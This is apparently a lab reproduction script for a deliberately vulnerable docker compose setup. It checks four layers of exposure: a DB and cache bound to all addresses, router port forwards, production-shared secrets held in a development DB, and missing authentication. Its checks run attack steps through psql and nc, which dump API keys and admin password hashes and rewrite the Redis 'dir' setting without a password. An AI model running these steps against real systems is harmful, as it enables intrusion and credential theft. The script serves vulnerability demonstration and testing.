#!/usr/bin/env bash
# main（脆弱性のある構成）で、4つの層の問題が実際に起きることを確かめる。
# 1件でも期待どおりでなければ終了コード 1 で止まる。
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-21280}"
BASE_URL="http://127.0.0.1:${PORT}"
RUN_ID="$(python3 -c 'import secrets; print(secrets.token_hex(6))')"

TMP_DIR="$(mktemp -d)"
trap 'rm -rf "$TMP_DIR"' EXIT

fail() {
  echo "FAIL: $*" >&2
  exit 1
}

echo "=== [0] Waiting for service readiness (${BASE_URL}/ready) ==="
ready_ok=0
for _ in $(seq 1 40); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  if printf '%s' "$resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-devport-lab" and d.get("variant")=="vulnerable-main" and d.get("db_ok") is True and d.get("cache_ok") is True and d.get("orders_seeded")==3 else 1)' 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: jusnity-devport-lab (vulnerable-main) did not become ready on ${BASE_URL}" >&2
  exit 1
fi
for svc in devbox db router scanner; do
  [[ -n "$(docker compose ps -q "$svc")" ]] || fail "service '${svc}' is not running in this compose project"
done

echo "=== [1] Layer 1: DB and cache listen on every address of the developer box (0.0.0.0) ==="
docker compose exec -T devbox python3 - > "$TMP_DIR/listen.json" <<'PY'
import ipaddress, json, socket

def listeners():
    out = []
    for path, v6 in (("/proc/net/tcp", False), ("/proc/net/tcp6", True)):
        try:
            lines = open(path).read().splitlines()[1:]
        except FileNotFoundError:
            continue
        for ln in lines:
            cols = ln.split()
            if cols[3] != "0A":
                continue
            addr_hex, port_hex = cols[1].split(":")
            raw = bytes.fromhex(addr_hex)
            ip = ipaddress.ip_address(b"".join(raw[i:i + 4][::-1] for i in range(0, len(raw), 4)))
            if v6 and ip.ipv4_mapped:
                ip = ip.ipv4_mapped
            out.append({"addr": str(ip), "port": int(port_hex, 16), "loopback": ip.is_loopback})
    return out

def probe(host, port):
    try:
        socket.create_connection((host, port), timeout=2).close()
        return "connected"
    except ConnectionRefusedError:
        return "refused"
    except OSError as e:
        return f"error:{type(e).__name__}"

lan_ip = socket.gethostbyname(socket.gethostname())
print(json.dumps({"lan_ip": lan_ip, "listeners": listeners(),
                  "lan_5432": probe(lan_ip, 5432), "lan_6379": probe(lan_ip, 6379)}))
PY
python3 - "$TMP_DIR/listen.json" <<'PY'
import ipaddress, json, sys
d = json.load(open(sys.argv[1]))
exposed = sorted({x["port"] for x in d["listeners"] if not x["loopback"]})
for port in (5432, 6379):
    if port not in exposed:
        sys.exit(f"FAIL: expected port {port} to listen on a non-loopback address, exposed={exposed}")
    if d[f"lan_{port}"] != "connected":
        sys.exit(f"FAIL: expected {d['lan_ip']}:{port} to accept connections, got {d[f'lan_{port}']}")
if ipaddress.ip_address(d["lan_ip"]).is_loopback:
    sys.exit("FAIL: could not determine the LAN address of devbox")
print(f"REPRODUCED Layer 1: non-loopback listeners on ports {exposed}; {d['lan_ip']}:5432 and :6379 accept connections from the LAN side.")
PY

echo "=== [2] Layer 2: the router forwards WAN ports to the developer box; the scanner reaches DB and cache ==="
if ! docker compose exec -T scanner psql -h router -p 15432 -U postgres -d lab_devdb -w -t -A -F '|' \
    -c "SELECT partner_code, api_key, app_id FROM partner_credentials ORDER BY partner_code" > "$TMP_DIR/partners.txt"; then
  fail "scanner could not read partner_credentials through router:15432"
fi
if ! docker compose exec -T scanner psql -h router -p 15432 -U postgres -d lab_devdb -w -t -A -F '|' \
    -c "SELECT login, password_salt, password_hash FROM admin_accounts ORDER BY login" > "$TMP_DIR/admins.txt"; then
  fail "scanner could not read admin_accounts through router:15432"
fi
if ! docker compose exec -T -e RUN_ID="$RUN_ID" scanner sh -c \
    '{ printf "PING\r\nCONFIG SET dir /tmp/lab-intruder-%s\r\nCONFIG GET dir\r\nQUIT\r\n" "$RUN_ID"; sleep 2; } | nc -w 3 router 16379' > "$TMP_DIR/cache.txt"; then
  fail "scanner could not talk to the cache through router:16379"
fi
python3 - "$TMP_DIR/cache.txt" "$RUN_ID" <<'PY'
import sys
lines = [x.rstrip("\r") for x in open(sys.argv[1], encoding="utf-8").read().splitlines()]
want = ["+PONG", "+OK", f"$/tmp/lab-intruder-{sys.argv[2]}", "+OK"]
if lines != want:
    sys.exit(f"FAIL: unexpected cache replies via router: {lines} (want {want})")
print("REPRODUCED Layer 2: scanner (WAN only) reached the DB via router:15432 and rewrote cache config via router:16379 without a password.")
PY

echo "=== [3] Layer 3: the development DB holds production-shared API keys, app IDs and admin password hashes ==="
python3 - "$TMP_DIR/partners.txt" "$TMP_DIR/admins.txt" <<'PY'
import hashlib, sys
partners = [l.split("|") for l in open(sys.argv[1], encoding="utf-8").read().split("\n") if l.strip()]
admins = [l.split("|") for l in open(sys.argv[2], encoding="utf-8").read().split("\n") if l.strip()]
want_keys = {
    "mall_a": ("demo-prodshared-apikey-mall-a-0001", "demo-prodshared-appid-mall-a-0001"),
    "mall_b": ("demo-prodshared-apikey-mall-b-0002", "demo-prodshared-appid-mall-b-0002"),
    "ship_c": ("demo-prodshared-apikey-ship-c-0003", "demo-prodshared-appid-ship-c-0003"),
}
got = {p[0]: (p[1], p[2]) for p in partners if len(p) == 3}
if got != want_keys:
    sys.exit(f"FAIL: partner credentials differ from the expected production-shared values: {sorted(got)}")
prod = {"admin_alpha": ("demo-prodsalt-a1", "demo-prod-admin-pass-a"), "admin_bravo": ("demo-prodsalt-b2", "demo-prod-admin-pass-b")}
seen = 0
for row in admins:
    if len(row) != 3 or row[0] not in prod:
        continue
    salt, pw = prod[row[0]]
    if row[1] == salt and row[2] == hashlib.sha256((salt + pw).encode()).hexdigest():
        seen += 1
if seen != 2:
    sys.exit(f"FAIL: expected 2 admin hashes identical to the production ones, got {seen}")
print("REPRODUCED Layer 3: 3 production-shared API keys/app IDs and 2 production admin hashes were readable from outside.")
PY

echo "=== [4] Layer 4: DB and cache accept connections without a valid password ==="
wrong_pw="wrong-${RUN_ID}"
su_out="$(docker compose exec -T -e PGPASSWORD="$wrong_pw" db psql -h 127.0.0.1 -U postgres -d lab_devdb -w -t -A -c "SELECT 'su-ok-${RUN_ID}'" 2>&1 || true)"
[[ "$su_out" == "su-ok-${RUN_ID}" ]] || fail "expected superuser login with a wrong password to succeed on main, got: ${su_out}"
app_out="$(docker compose exec -T -e PGPASSWORD=lab_app_pass_v1 db psql -h 127.0.0.1 -U lab_app -d lab_devdb -w -t -A -c "SELECT count(*) FROM test_orders" 2>&1 || true)"
[[ "$app_out" == "3" ]] || fail "expected lab_app login with the leaked password to succeed on main, got: ${app_out}"
docker compose exec -T devbox python3 - > "$TMP_DIR/cache_auth.txt" <<'PY'
import socket
s = socket.create_connection(("127.0.0.1", 6379), timeout=3)
f = s.makefile("rwb")
f.write(b"PING\r\nQUIT\r\n"); f.flush()
print(f.readline().decode().strip())
s.close()
PY
[[ "$(cat "$TMP_DIR/cache_auth.txt")" == "+PONG" ]] || fail "expected the cache to answer PING without AUTH on main"
echo "REPRODUCED Layer 4: superuser login with a wrong password, lab_app with the leaked password, and cache commands without AUTH all succeeded."

echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
